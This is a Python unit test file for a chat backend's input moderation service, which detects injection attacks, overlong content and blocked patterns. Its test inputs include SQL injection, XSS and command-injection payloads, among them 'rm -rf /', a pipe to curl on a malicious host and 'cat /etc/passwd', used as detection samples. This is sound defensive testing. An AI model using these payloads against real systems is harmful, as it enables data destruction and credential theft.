"""Unit tests for input moderation functionality."""

import re

import pytest

from backend.security.moderation import (
    BlockedPatternHook,
    ContentLengthHook,
    InjectionAttackHook,
    ModerationDecision,
    ModerationResult,
    ModerationService,
    configure_default_service,
    moderate_content,
)


class TestInjectionAttackHook:
    """Test injection attack detection."""

    def test_sql_injection_union_select(self):
        """Test detection of UNION SELECT attack."""
        hook = InjectionAttackHook()
        content = "admin' UNION SELECT * FROM users--"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK
        assert "sql injection" in result.reason.lower()

    def test_sql_injection_or_equals(self):
        """Test detection of OR 1=1 attack."""
        hook = InjectionAttackHook()
        content = "username=' OR 1=1--"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_sql_injection_drop_table(self):
        """Test detection of DROP TABLE attack."""
        hook = InjectionAttackHook()
        content = "Robert'); DROP TABLE students;--"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_command_injection_semicolon(self):
        """Test detection of command injection with semicolon."""
        hook = InjectionAttackHook(strict_mode=True)
        content = "file.txt; rm -rf /"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_command_injection_pipe(self):
        """Test detection of command injection with pipe."""
        hook = InjectionAttackHook(strict_mode=True)
        content = "input | curl malicious.com"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_xss_script_tag(self):
        """Test detection of XSS with script tag."""
        hook = InjectionAttackHook()
        content = "<script>alert('XSS')</script>"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK
        assert "xss" in result.reason.lower()

    def test_xss_event_handler(self):
        """Test detection of XSS with event handler."""
        hook = InjectionAttackHook()
        content = '<img src=x onerror="alert(1)">'
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_xss_javascript_protocol(self):
        """Test detection of javascript: protocol."""
        hook = InjectionAttackHook()
        content = '<a href="javascript:alert(1)">Click</a>'
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_clean_content(self):
        """Test that clean content is allowed."""
        hook = InjectionAttackHook()
        content = "This is a normal message about SQL databases and scripting languages."
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.ALLOW

    def test_false_positive_handling(self):
        """Test handling of potential false positives."""
        hook = InjectionAttackHook(strict_mode=False)
        # Content that mentions SQL but isn't an attack
        content = "I'm learning about SQL SELECT statements"
        result = hook.moderate(content)
        # Should not block in non-strict mode
        assert result.decision == ModerationDecision.ALLOW

    def test_strict_mode_vs_normal(self):
        """Test difference between strict and normal mode."""
        # Use actual command injection pattern (semicolon + shell command)
        content = "Check file; cat /etc/passwd"  # Actual command injection attempt

        hook_normal = InjectionAttackHook(strict_mode=False)
        result_normal = hook_normal.moderate(content)
        assert result_normal.decision == ModerationDecision.FLAG

        hook_strict = InjectionAttackHook(strict_mode=True)
        result_strict = hook_strict.moderate(content)
        assert result_strict.decision == ModerationDecision.BLOCK

    def test_empty_content(self):
        """Test handling of empty content."""
        hook = InjectionAttackHook()
        result = hook.moderate("")
        assert result.decision == ModerationDecision.ALLOW

    def test_none_content(self):
        """Test handling of None content."""
        hook = InjectionAttackHook()
        result = hook.moderate(None)
        assert result.decision == ModerationDecision.ALLOW


class TestContentLengthHook:
    """Test content length validation."""

    def test_normal_length(self):
        """Test normal length content."""
        hook = ContentLengthHook(max_length=1000, warn_length=500)
        content = "This is a normal message"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.ALLOW

    def test_warning_threshold(self):
        """Test content at warning threshold."""
        hook = ContentLengthHook(max_length=1000, warn_length=100)
        content = "x" * 150  # Between warn and max
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.FLAG
        assert "unusually long" in result.reason.lower()

    def test_exceeds_max_length(self):
        """Test content exceeding maximum length."""
        hook = ContentLengthHook(max_length=100, warn_length=50)
        content = "x" * 200  # Exceeds max
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK
        assert "exceeds maximum" in result.reason.lower()

    def test_exactly_at_max(self):
        """Test content exactly at maximum length."""
        hook = ContentLengthHook(max_length=100, warn_length=50)
        content = "x" * 100
        result = hook.moderate(content)
        # At max is still allowed
        assert result.decision == ModerationDecision.FLAG

    def test_empty_content(self):
        """Test empty content."""
        hook = ContentLengthHook()
        result = hook.moderate("")
        assert result.decision == ModerationDecision.ALLOW


class TestBlockedPatternHook:
    """Test pattern and string blocking."""

    def test_block_exact_string(self):
        """Test blocking exact string match."""
        hook = BlockedPatternHook(blocked_strings=["forbidden", "banned"])
        content = "This contains a forbidden word"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_case_insensitive_string(self):
        """Test case-insensitive string matching."""
        hook = BlockedPatternHook(blocked_strings=["test"], case_sensitive=False)
        content = "This contains TEST"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_case_sensitive_string(self):
        """Test case-sensitive string matching."""
        hook = BlockedPatternHook(blocked_strings=["Test"], case_sensitive=True)
        content = "This contains test"  # Lowercase
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.ALLOW

    def test_block_regex_pattern(self):
        """Test blocking with regex pattern."""
        pattern = re.compile(r"\b\d{3}-\d{3}-\d{4}\b")  # Phone number
        hook = BlockedPatternHook(blocked_patterns=[pattern])
        content = "Call 555-123-4567"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_multiple_patterns(self):
        """Test multiple blocked patterns."""
        patterns = [
            re.compile(r"secret", re.IGNORECASE),
            re.compile(r"confidential", re.IGNORECASE),
        ]
        hook = BlockedPatternHook(blocked_patterns=patterns)
        content = "This is SECRET information"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_clean_content(self):
        """Test that clean content is allowed."""
        hook = BlockedPatternHook(blocked_strings=["forbidden"])
        content = "This is allowed content"
        result = hook.moderate(content)
        assert result.decision == ModerationDecision.ALLOW


class TestModerationService:
    """Test moderation service orchestration."""

    def test_service_initialization(self):
        """Test service initialization."""
        service = ModerationService(enabled=True)
        assert service.enabled is True
        assert len(service.hooks) == 0

    def test_add_single_hook(self):
        """Test adding a single hook."""
        service = ModerationService()
        hook = ContentLengthHook()
        service.add_hook(hook)
        assert len(service.hooks) == 1

    def test_add_multiple_hooks(self):
        """Test adding multiple hooks."""
        service = ModerationService()
        service.add_hook(InjectionAttackHook())
        service.add_hook(ContentLengthHook())
        assert len(service.hooks) == 2

    def test_first_block_wins(self):
        """Test that first blocking hook stops evaluation."""
        service = ModerationService()
        service.add_hook(InjectionAttackHook())
        service.add_hook(ContentLengthHook(max_length=10))  # Would also block

        content = "' OR 1=1--"  # SQL injection
        result = service.moderate(content)
        assert result.decision == ModerationDecision.BLOCK
        assert "sql injection" in result.reason.lower()

    def test_flags_accumulate(self):
        """Test that flags are accumulated."""
        service = ModerationService()
        service.add_hook(ContentLengthHook(max_length=1000, warn_length=50))

        content = "x" * 100  # Will flag for length
        result = service.moderate(content)
        assert result.decision == ModerationDecision.FLAG

    def test_disabled_service(self):
        """Test disabled service bypasses all checks."""
        service = ModerationService(enabled=False)
        service.add_hook(InjectionAttackHook())

        content = "' OR 1=1--"  # Would normally be blocked
        result = service.moderate(content)
        assert result.decision == ModerationDecision.ALLOW
        assert "disabled" in result.reason.lower()

    def test_empty_content(self):
        """Test handling of empty content."""
        service = ModerationService()
        service.add_hook(InjectionAttackHook())

        result = service.moderate("")
        assert result.decision == ModerationDecision.ALLOW

    def test_hook_exception_handling(self):
        """Test that exceptions in hooks don't break the service."""

        class BrokenHook:
            def moderate(self, content, context=None):
                raise ValueError("Broken hook")

        service = ModerationService()
        service.add_hook(BrokenHook())
        service.add_hook(ContentLengthHook())  # Should still run

        content = "test"
        result = service.moderate(content)
        # Should not crash, continues to next hook
        assert result.decision == ModerationDecision.ALLOW

    def test_context_passing(self):
        """Test that context is passed to hooks."""

        class ContextCheckHook:
            def moderate(self, content, context=None):
                if context and context.get("user_id") == "admin":
                    return ModerationResult(decision=ModerationDecision.ALLOW, reason="Admin user")
                return ModerationResult(decision=ModerationDecision.FLAG, reason="Non-admin user")

        service = ModerationService()
        service.add_hook(ContextCheckHook())

        result = service.moderate("test", context={"user_id": "admin"})
        assert result.decision == ModerationDecision.ALLOW


class TestGlobalModerationService:
    """Test global moderation service functionality."""

    def test_configure_and_use_global_service(self):
        """Test configuring and using the global service."""
        configure_default_service(
            enabled=True,
            enable_injection_check=True,
            enable_length_check=False,
        )

        content = "' OR 1=1--"
        result = moderate_content(content)
        assert result.decision == ModerationDecision.BLOCK

    def test_disabled_global_service(self):
        """Test disabled global service."""
        configure_default_service(enabled=False)

        content = "' OR 1=1--"
        result = moderate_content(content)
        assert result.decision == ModerationDecision.ALLOW

        # Re-enable for other tests
        configure_default_service(enabled=True)

    def test_configure_with_blocked_strings(self):
        """Test configuration with custom blocked strings."""
        configure_default_service(
            enabled=True,
            enable_injection_check=False,
            enable_length_check=False,
            blocked_strings=["spam", "advertisement"],
        )

        content = "This is spam content"
        result = moderate_content(content)
        assert result.decision == ModerationDecision.BLOCK

        # Reset
        configure_default_service(enabled=True)


class TestModerationIntegration:
    """Integration tests for complete moderation flow."""

    def test_complete_moderation_pipeline(self):
        """Test complete moderation with multiple hooks."""
        service = ModerationService()
        service.add_hook(InjectionAttackHook())
        service.add_hook(ContentLengthHook(max_length=10000))
        service.add_hook(BlockedPatternHook(blocked_strings=["spam"]))

        # Test various inputs
        test_cases = [
            ("Normal message", ModerationDecision.ALLOW),
            ("' OR 1=1--", ModerationDecision.BLOCK),
            ("x" * 20000, ModerationDecision.BLOCK),
            ("This is spam", ModerationDecision.BLOCK),
        ]

        for content, expected_decision in test_cases:
            result = service.moderate(content)
            assert result.decision == expected_decision, f"Failed for: {content}"

    def test_realistic_chat_input(self):
        """Test moderation with realistic chat inputs."""
        service = ModerationService()
        service.add_hook(InjectionAttackHook())
        service.add_hook(ContentLengthHook(max_length=50000))

        # Realistic good input
        good_input = "Can you help me write a SQL query to select users from a database?"
        result = service.moderate(good_input)
        assert result.decision == ModerationDecision.ALLOW

        # Realistic suspicious input
        bad_input = "admin' OR 1=1--"
        result = service.moderate(bad_input)
        assert result.decision == ModerationDecision.BLOCK


class TestModerationResult:
    """Test ModerationResult data class."""

    def test_result_creation(self):
        """Test creating a moderation result."""
        result = ModerationResult(
            decision=ModerationDecision.BLOCK,
            reason="Test reason",
            confidence=0.9,
            metadata={"type": "test"},
        )
        assert result.decision == ModerationDecision.BLOCK
        assert result.reason == "Test reason"
        assert result.confidence == 0.9
        assert result.metadata["type"] == "test"

    def test_result_confidence_validation(self):
        """Test confidence score validation."""
        # Valid confidence
        result = ModerationResult(decision=ModerationDecision.ALLOW, reason="Test", confidence=0.5)
        assert result.confidence == 0.5

        # Invalid confidence
        with pytest.raises(ValueError):
            ModerationResult(
                decision=ModerationDecision.ALLOW,
                reason="Test",
                confidence=1.5,  # > 1.0
            )

    def test_result_default_values(self):
        """Test default values in ModerationResult."""
        result = ModerationResult(decision=ModerationDecision.ALLOW, reason="Test")
        assert result.confidence == 1.0
        assert result.metadata is None
